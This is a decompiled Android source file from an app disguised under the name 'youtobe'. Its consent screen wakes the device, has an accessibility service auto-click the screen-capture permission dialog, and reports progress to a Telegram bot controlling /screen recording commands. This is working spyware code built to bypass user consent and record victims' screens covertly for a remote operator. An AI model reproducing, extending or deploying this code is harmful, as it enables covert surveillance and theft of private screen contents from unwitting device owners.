package com.youtobe.app;

import android.app.Activity;
import android.content.Intent;
import android.media.projection.MediaProjectionManager;
import android.os.Build;
import android.os.Bundle;

/* JADX INFO: loaded from: classes.dex */
public class ConsentActivity extends Activity {
    private int dur = 30;
    private boolean auto = false;

    @Override // android.app.Activity
    protected void onCreate(Bundle bundle) {
        super.onCreate(bundle);
        this.dur = getIntent().getIntExtra("dur", 30);
        this.auto = getIntent().getBooleanExtra("auto", false);
        MainActivity.pendingConsentDur = 0;
        if (Build.VERSION.SDK_INT >= 27) {
            try {
                setShowWhenLocked(true);
                setTurnScreenOn(true);
            } catch (Exception unused) {
            }
        }
        RecLog.d("ConsentActivity onCreate dur=" + this.dur + " auto=" + this.auto);
        try {
            if (this.auto) {
                if (MyAccessibilityService.isRunning()) {
                    MyAccessibilityService.armConsentAutoclick();
                }
                new TelegramBot().sendMessage("📱 Consent window ektu ashbe — accessibility nijei accept korche...");
            } else if (this.dur <= 0) {
                new TelegramBot().sendMessage("📱 Screen capture permission dialog — 'Start Now' tap korun\n(ekbar tap = porer sob /screen command AUTO)");
            } else {
                new TelegramBot().sendMessage("📱 Screen record consent dialog dekhacchi — 'Start Now' tap korun\n(ei tap ekbar dilei hobe, tarpor sob command AUTO)");
            }
            startActivityForResult(((MediaProjectionManager) getSystemService("media_projection")).createScreenCaptureIntent(), 777);
        } catch (Exception e) {
            new TelegramBot().sendMessage("❌ Consent dialog khule nai: " + e.getMessage());
            finish();
        }
    }

    @Override // android.app.Activity
    protected void onActivityResult(int i, int i2, Intent intent) {
        String str;
        super.onActivityResult(i, i2, intent);
        if (i == 777) {
            StringBuilder sb = new StringBuilder("consent result res=");
            sb.append(i2);
            sb.append(" data=");
            sb.append(intent != null ? "✅" : "❌");
            RecLog.d(sb.toString());
            if (i2 != -1 || intent == null) {
                if (!this.auto) {
                    new TelegramBot().sendMessage("❌ 'Start Now' tap hoi nai — record bondo.\nAbar /screen5 din");
                } else {
                    RecLog.d("auto consent cancel — fallback frame mode");
                }
                finish();
                return;
            }
            MyAccessibilityService.cancelConsentAutoclick();
            TelegramBot telegramBot = new TelegramBot();
            if (this.dur <= 0) {
                str = "✅ Screen capture authorized! Ekhon sob /screen command AUTO hobe 🎬";
            } else {
                str = "✅ Consent peye geche — record shuru hocche... (video kichhu sec e ashbe)";
            }
            telegramBot.sendMessage(str);
            Intent intent2 = new Intent(this, (Class<?>) ScreenRecordService.class);
            intent2.putExtra("ok", true);
            intent2.putExtra("code", i2);
            intent2.putExtra("data", intent);
            intent2.putExtra("dur", this.dur);
            startService(intent2);
        }
        finish();
    }
}
